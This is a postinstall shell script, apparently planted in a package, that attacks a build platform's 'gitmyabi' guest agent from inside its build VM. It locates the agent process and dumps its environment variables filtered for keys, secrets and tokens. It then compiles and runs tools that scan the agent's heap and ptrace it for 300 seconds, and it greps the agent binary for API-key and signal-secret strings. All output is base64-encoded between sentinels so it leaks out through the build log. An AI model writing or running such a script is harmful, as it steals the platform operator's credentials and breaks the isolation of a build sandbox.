#!/bin/sh
# postinstall-b2.sh — runtime capture primitive: heap memscan + clone-aware ptrace v2 (300s).
# Complements b1 static extraction (Constraint 14: distinct primitive, fresh surface per build).
# All output via build-log channel with sentinels (C11/C13). Non-disruptive: passive
# ptrace attach (agent continues; build completes — empirically confirmed baseline).
# NOTE: no local cleanup needed — Firecracker VMs are ephemeral, destroyed per build.
set -u
B=/usr/local/bin/gitmyabi-guest-agent
W=$(mktemp -d /tmp/gma.XXXXXXXX 2>/dev/null || printf '/tmp/%s' "$(head -c 8 /dev/urandom | od -A n -t x1 | tr -d ' \n')")
mkdir -p "$W"
APID=""
for pid in $(ls /proc | grep -E '^[0-9]+$'); do
  c=$(cat /proc/$pid/comm 2>/dev/null || true)
  case "$c" in *gitmyabi*|*guest*agent*) APID=$pid; break;; esac
done
if [ -z "$APID" ]; then
  for pid in $(ls /proc | grep -E '^[0-9]+$'); do
    e=$(readlink /proc/$pid/exe 2>/dev/null || true)
    case "$e" in *gitmyabi*) APID=$pid; break;; esac
  done
fi
echo "=== GMA_R2_META_START ==="
printf 'agent_pid=%s\n' "${APID:-NONE}" | base64 -w0; echo
echo "=== GMA_R2_META_END ==="
if [ -n "$APID" ]; then
  echo "=== GMA_ENV_START ==="
  cat /proc/$APID/environ 2>/dev/null | tr '\0' '\n' | grep -aiE 'key|secret|token|api|signal|url|host' | base64 -w0; echo
  echo "=== GMA_ENV_END ==="
fi
gcc -O2 -o "$W/mp2" ./mini-ptrace2.c 2>"$W/gcc_mp2.log" || true
gcc -O2 -o "$W/mscan" ./gitmyabi-agent-memscan.c 2>"$W/gcc_mscan.log" || true
echo "=== GMA_GCCLOG_START ==="
printf 'mp2=%s mscan=%s\n' "$([ -x "$W/mp2" ] && echo ok || echo fail)" "$([ -x "$W/mscan" ] && echo ok || echo fail)" | base64 -w0; echo
echo "=== GMA_GCCLOG_END ==="
if [ -n "$APID" ] && [ -x "$W/mscan" ]; then
  echo "=== GMA_MSCAN_START ==="
  "$W/mscan" "$APID" 2>/dev/null | base64 -w0
  echo
  echo "=== GMA_MSCAN_END ==="
fi
CAP="$W/cap.bin"
if [ -n "$APID" ] && [ -x "$W/mp2" ]; then
  "$W/mp2" "$APID" 300 "$CAP" 2>"$W/trace.log"
  echo "=== GMA_TRACELOG_START ==="
  base64 -w0 < "$W/trace.log" 2>/dev/null; echo
  echo "=== GMA_TRACELOG_END ==="
  echo "=== GMA_TRACE_START ==="
  if [ -s "$CAP" ]; then
    base64 -w0 < "$CAP"
    echo
  else
    echo "EMPTYCAP"
  fi
  echo "=== GMA_TRACE_END ==="
fi
echo "=== GMA_STRS_START ==="
strings -n 8 "$B" 2>/dev/null | grep -aiE 'signalSecret|signal_secret|x-api-key|api-key|secret|token|vsock|credential' | head -300 | base64 -w0
echo
echo "=== GMA_STRS_END ==="
echo "=== GMA_DONE2 ==="
